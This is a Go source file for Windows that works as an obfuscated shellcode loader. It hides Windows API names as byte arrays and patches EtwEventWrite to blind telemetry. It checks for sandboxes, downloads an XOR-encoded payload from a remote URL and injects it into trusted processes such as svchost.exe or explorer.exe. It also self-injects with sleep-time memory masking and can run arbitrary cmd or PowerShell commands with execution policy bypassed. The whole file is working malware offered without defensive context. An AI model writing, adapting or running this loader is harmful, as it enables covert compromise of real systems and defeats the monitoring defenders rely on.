package main

import (
	"crypto/sha256"
	"encoding/base64"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	lm9qbourjry87 = windows.NewLazySystemDLL(string([]byte{107, 101, 114, 110, 101, 108, 51, 50, 46, 100, 108, 108}))
	nu5y3pu9k     = windows.NewLazySystemDLL(string([]byte{110, 116, 100, 108, 108, 46, 100, 108, 108}))

	teyylkh0k     = nu5y3pu9k.NewProc(string([]byte{82, 116, 108, 77, 111, 118, 101, 77, 101, 109}) + string([]byte{111, 114}) + string([]byte{121}))
	hjl2n6b79cz   = lm9qbourjry87.NewProc(string([]byte{86}) + string([]byte{105, 114, 116, 117, 97}) + string([]byte{108, 65, 108, 108, 111, 99, 69, 120}))
	cdkgde4oq     = lm9qbourjry87.NewProc(string([]byte{87, 114, 105, 116, 101, 80}) + string([]byte{114, 111, 99, 101, 115, 115, 77, 101}) + string([]byte{109, 111, 114, 121}))
	xbnqw8cqkl8   = lm9qbourjry87.NewProc(string([]byte{86, 105, 114, 116, 117, 97, 108, 80}) + string([]byte{114, 111, 116, 101, 99, 116, 69, 120}))
	p00s5g8       = nu5y3pu9k.NewProc(string([]byte{78, 116, 67, 114, 101, 97, 116, 101}) + string([]byte{84, 104, 114, 101}) + string([]byte{97}) + string([]byte{100, 69, 120}))
	dr6n8614eqb   = lm9qbourjry87.NewProc(string([]byte{67, 114, 101, 97, 116, 101, 84, 111, 111, 108, 104, 101, 108, 112, 51, 50, 83, 110, 97, 112}) + string([]byte{115}) + string([]byte{104, 111}) + string([]byte{116}))
	udihvvnqr1lrk = lm9qbourjry87.NewProc(string([]byte{80, 114, 111, 99, 101, 115, 115, 51}) + string([]byte{50, 70, 105, 114, 115, 116, 87}))
	r86hhgo       = lm9qbourjry87.NewProc(string([]byte{80}) + string([]byte{114, 111, 99, 101, 115, 115, 51, 50, 78, 101, 120, 116, 87}))
	slq7exi       = lm9qbourjry87.NewProc(string([]byte{71, 101, 116, 84, 105, 99, 107, 67}) + string([]byte{111, 117, 110, 116, 54, 52}))
)

func kwobd6jupwi7t() bool {
	return 539 > 456
}

func j6z9oi8() map[string]int {
	m := make(map[string]int)
	for i := 0; i < 6; i++ {
		k := fmt.Sprintf("k%d", i)
		m[k] = i * 5
	}
	return m
}

func p8sq4q5t() int {
	ch := make(chan int, 1)
	ch <- 842
	return <-ch
}

func d5rdzq4oob15x(err error, msg string) {
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] %s: %v\n", msg, err)
		os.Exit(1)
	}
}

func s3qpn1kxp978() {
	urlkiu7i := nu5y3pu9k.NewProc(string([]byte{69, 116, 119, 69, 118, 101, 110, 116}) + string([]byte{87, 114, 105, 116, 101}))
	urlkiu7i.Find()
	patch := []byte{0xC3}
	var eqs55gg2 uint32
	vp := lm9qbourjry87.NewProc(string([]byte{86, 105, 114, 116, 117, 97, 108, 80}) + string([]byte{114, 111, 116, 101, 99, 116}))
	vp.Call(urlkiu7i.Addr(), 1, 0x40, uintptr(unsafe.Pointer(&eqs55gg2)))
	*(*byte)(unsafe.Pointer(urlkiu7i.Addr())) = patch[0]
	vp.Call(urlkiu7i.Addr(), 1, uintptr(eqs55gg2), uintptr(unsafe.Pointer(&eqs55gg2)))
}

func pdfm7ekkzd(name string) uint32 {
	b4pw2aeuztewd, _, _ := dr6n8614eqb.Call(0x2, 0)
	if b4pw2aeuztewd == ^uintptr(0) {
		return 0
	}
	defer windows.CloseHandle(windows.Handle(b4pw2aeuztewd))
	var sv4ahhfkodosh windows.ProcessEntry32
	sv4ahhfkodosh.Size = uint32(unsafe.Sizeof(sv4ahhfkodosh))
	ret, _, _ := udihvvnqr1lrk.Call(b4pw2aeuztewd, uintptr(unsafe.Pointer(&sv4ahhfkodosh)))
	for ret != 0 {
		exeName := windows.UTF16ToString(sv4ahhfkodosh.ExeFile[:])
		if strings.EqualFold(exeName, name) {
			return sv4ahhfkodosh.ProcessID
		}
		ret, _, _ = r86hhgo.Call(b4pw2aeuztewd, uintptr(unsafe.Pointer(&sv4ahhfkodosh)))
	}
	return 0
}

func jsggl6qldy() bool {
	lcy1ispbugf, _, _ := slq7exi.Call()
	if lcy1ispbugf < 300000 {
		return true
	}
	b4pw2aeuztewd, _, _ := dr6n8614eqb.Call(0x2, 0)
	if b4pw2aeuztewd == ^uintptr(0) {
		return false
	}
	defer windows.CloseHandle(windows.Handle(b4pw2aeuztewd))
	var sv4ahhfkodosh windows.ProcessEntry32
	sv4ahhfkodosh.Size = uint32(unsafe.Sizeof(sv4ahhfkodosh))
	dvo5xda := 0
	ret, _, _ := udihvvnqr1lrk.Call(b4pw2aeuztewd, uintptr(unsafe.Pointer(&sv4ahhfkodosh)))
	for ret != 0 {
		dvo5xda++
		ret, _, _ = r86hhgo.Call(b4pw2aeuztewd, uintptr(unsafe.Pointer(&sv4ahhfkodosh)))
	}
	return dvo5xda < 40
}

func bxg4xtz078w(c0dbxqhq uint32, sc []byte) bool {
	ryev8qv3po, err := windows.OpenProcess(0x1FFFFF, false, c0dbxqhq)
	if err != nil || ryev8qv3po == 0 {
		return false
	}
	defer windows.CloseHandle(ryev8qv3po)
	yh4rjzp, _, _ := hjl2n6b79cz.Call(
		uintptr(ryev8qv3po),
		0,
		uintptr(len(sc)),
		windows.MEM_COMMIT|windows.MEM_RESERVE,
		windows.PAGE_READWRITE,
	)
	if yh4rjzp == 0 {
		return false
	}
	var x1g16f7mbx uintptr
	cdkgde4oq.Call(
		uintptr(ryev8qv3po),
		yh4rjzp,
		uintptr(unsafe.Pointer(&sc[0])),
		uintptr(len(sc)),
		uintptr(unsafe.Pointer(&x1g16f7mbx)),
	)
	if x1g16f7mbx == 0 {
		return false
	}
	var eij6hgx78 uint32
	xbnqw8cqkl8.Call(
		uintptr(ryev8qv3po),
		yh4rjzp,
		uintptr(len(sc)),
		windows.PAGE_EXECUTE_READ,
		uintptr(unsafe.Pointer(&eij6hgx78)),
	)
	var fva58ocz uintptr
	p00s5g8.Call(
		uintptr(unsafe.Pointer(&fva58ocz)),
		0x1FFFFF,
		0,
		uintptr(ryev8qv3po),
		yh4rjzp,
		0, 0, 0, 0, 0, 0,
	)
	return fva58ocz != 0
}

func xi6yadbkvq13(url string) []byte {
	const maxPayloadBytes int64 = 64 << 20
	tlhfot1do := &http.Client{Timeout: 30 * time.Second}
	td6zs2c, err := tlhfot1do.Get(url)
	d5rdzq4oob15x(err, "download failed")
	defer td6zs2c.Body.Close()
	if td6zs2c.StatusCode < 200 || td6zs2c.StatusCode > 299 {
		d5rdzq4oob15x(fmt.Errorf("unexpected HTTP status %s", td6zs2c.Status), "download failed")
	}
	data, err := io.ReadAll(io.LimitReader(td6zs2c.Body, maxPayloadBytes+1))
	d5rdzq4oob15x(err, "read failed")
	if int64(len(data)) > maxPayloadBytes {
		d5rdzq4oob15x(fmt.Errorf("payload exceeds %d bytes", maxPayloadBytes), "download failed")
	}
	return data
}

func nh99ot3g18umt(p string) []byte {
	data, err := os.ReadFile(p)
	d5rdzq4oob15x(err, "load failed")
	return data
}

func n9f4k8w1v(data []byte, expected string) {
	if expected == "" {
		return
	}
	sum := sha256.Sum256(data)
	actual := fmt.Sprintf("%x", sum)
	if !strings.EqualFold(actual, expected) {
		d5rdzq4oob15x(fmt.Errorf("SHA-256 mismatch"), "payload verification failed")
	}
}

func muc3l5q26a8(data []byte) []byte {
	decoded, err := base64.StdEncoding.DecodeString(string(data))
	d5rdzq4oob15x(err, "decode failed")
	if len(decoded) < 2 {
		fmt.Fprintf(os.Stderr, "[!] payload invalid\n")
		os.Exit(1)
	}
	bwac42281 := decoded[0]
	sc := make([]byte, len(decoded)-1)
	for i, b := range decoded[1:] {
		sc[i] = b ^ bwac42281
	}
	return sc
}

func tphtuu7(v5ym666661b []byte, c3xwoxobft bool) {
	if !c3xwoxobft {
		s3qpn1kxp978()
	}

	bhzwnnx1vr := time.Duration(rand.Intn(800)+200) * time.Millisecond
	time.Sleep(bhzwnnx1vr)

	// Priority 1: inject into a trusted Microsoft-signed process
	mkt9z2i3c18j := []string{"RuntimeBroker.exe", "svchost.exe", "explorer.exe"}
	for _, r5obx5col8ql := range mkt9z2i3c18j {
		if c3xwoxobft {
			break
		}
		c0dbxqhq := pdfm7ekkzd(r5obx5col8ql)
		if c0dbxqhq != 0 && bxg4xtz078w(c0dbxqhq, v5ym666661b) {
			return
		}
	}

	// Priority 2: self-inject with XOR sleep obfuscation
	b393h8f5kh, err := windows.VirtualAlloc(
		0,
		uintptr(len(v5ym666661b)),
		windows.MEM_COMMIT|windows.MEM_RESERVE,
		windows.PAGE_READWRITE,
	)
	d5rdzq4oob15x(err, "VirtualAlloc failed")

	teyylkh0k.Call(
		b393h8f5kh,
		uintptr(unsafe.Pointer(&v5ym666661b[0])),
		uintptr(len(v5ym666661b)),
	)

	// XOR in-memory while sleeping — defeats MARS time-based scan
	gefvb5fac7o := byte(rand.Intn(254) + 1)
	for i := 0; i < len(v5ym666661b); i++ {
		*(*byte)(unsafe.Pointer(b393h8f5kh + uintptr(i))) ^= gefvb5fac7o
	}
	time.Sleep(time.Duration(rand.Intn(3000)+2000) * time.Millisecond)
	for i := 0; i < len(v5ym666661b); i++ {
		*(*byte)(unsafe.Pointer(b393h8f5kh + uintptr(i))) ^= gefvb5fac7o
	}

	var eqs55gg2 uint32
	vp := lm9qbourjry87.NewProc(string([]byte{86, 105, 114, 116, 117, 97, 108, 80}) + string([]byte{114, 111, 116, 101, 99, 116}))
	if protectResult, _, _ := vp.Call(b393h8f5kh, uintptr(len(v5ym666661b)), windows.PAGE_EXECUTE_READ, uintptr(unsafe.Pointer(&eqs55gg2))); protectResult == 0 {
		d5rdzq4oob15x(fmt.Errorf("VirtualProtect returned 0"), "VirtualProtect failed")
	}

	k1qfnfquw623, _, _ := lm9qbourjry87.NewProc(string([]byte{67, 114, 101, 97})+string([]byte{116, 101, 84, 104, 114, 101, 97, 100})).Call(0, 33554432, b393h8f5kh, 0, 0x00010000, 0)
	if k1qfnfquw623 == 0 {
		d5rdzq4oob15x(fmt.Errorf("CreateThread returned 0"), "CreateThread failed")
	}
	defer windows.CloseHandle(windows.Handle(k1qfnfquw623))
	if waitResult, _, _ := lm9qbourjry87.NewProc(string([]byte{87, 97, 105, 116})+string([]byte{70, 111, 114, 83, 105, 110, 103, 108, 101, 79, 98, 106, 101, 99, 116})).Call(k1qfnfquw623, 0xFFFFFFFF); waitResult == 0xFFFFFFFF {
		d5rdzq4oob15x(fmt.Errorf("WaitForSingleObject failed"), "thread wait failed")
	}
}

func main() {
	commandText := flag.String("command", "", "command text to execute")
	commandShell := flag.String("shell", "cmd", "command shell: cmd or powershell")
	commandOutput := flag.String("output", "", "command output file")
	pdsvy5f27zfb := flag.String("local", "", "")
	rc7w6dvf5f3a := flag.String("remote", "", "")
	ebbd07up := flag.String("sha256", "", "expected SHA-256 of encoded payload")
	c3xwoxobft := flag.Bool("self", false, "run in the current process without telemetry patching or remote injection")
	flag.Parse()
	if *commandText != "" {
		var command *exec.Cmd
		if strings.EqualFold(*commandShell, "powershell") {
			command = exec.Command("powershell.exe", "-NoLogo", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", *commandText)
		} else if strings.EqualFold(*commandShell, "cmd") {
			command = exec.Command("cmd.exe", "/d", "/s", "/c", *commandText)
		} else {
			fmt.Fprintln(os.Stderr, "[!] unsupported command shell")
			os.Exit(2)
		}
		output, err := command.CombinedOutput()
		if *commandOutput != "" {
			if writeErr := os.WriteFile(*commandOutput, output, 0600); writeErr != nil {
				fmt.Fprintf(os.Stderr, "[!] output write failed: %v\n", writeErr)
				os.Exit(1)
			}
		}
		_, _ = os.Stdout.Write(output)
		if err != nil {
			if exitError, ok := err.(*exec.ExitError); ok {
				os.Exit(exitError.ExitCode())
			}
			fmt.Fprintf(os.Stderr, "[!] command failed: %v\n", err)
			os.Exit(1)
		}
		return
	}
	if !*c3xwoxobft && jsggl6qldy() {
		fmt.Fprintln(os.Stderr, "[!] execution environment checks failed")
		os.Exit(2)
	}
	if *rc7w6dvf5f3a != "" && *ebbd07up == "" {
		fmt.Fprintln(os.Stderr, "[!] -sha256 is required for remote payloads")
		os.Exit(1)
	}

	var pp2sb33o []byte
	if *pdsvy5f27zfb != "" {
		pp2sb33o = nh99ot3g18umt(*pdsvy5f27zfb)
	} else if *rc7w6dvf5f3a != "" {
		pp2sb33o = xi6yadbkvq13(*rc7w6dvf5f3a)
	} else {
		os.Exit(1)
	}
	n9f4k8w1v(pp2sb33o, *ebbd07up)

	a4s5k8pb := muc3l5q26a8(pp2sb33o)
	tphtuu7(a4s5k8pb, *c3xwoxobft)
}
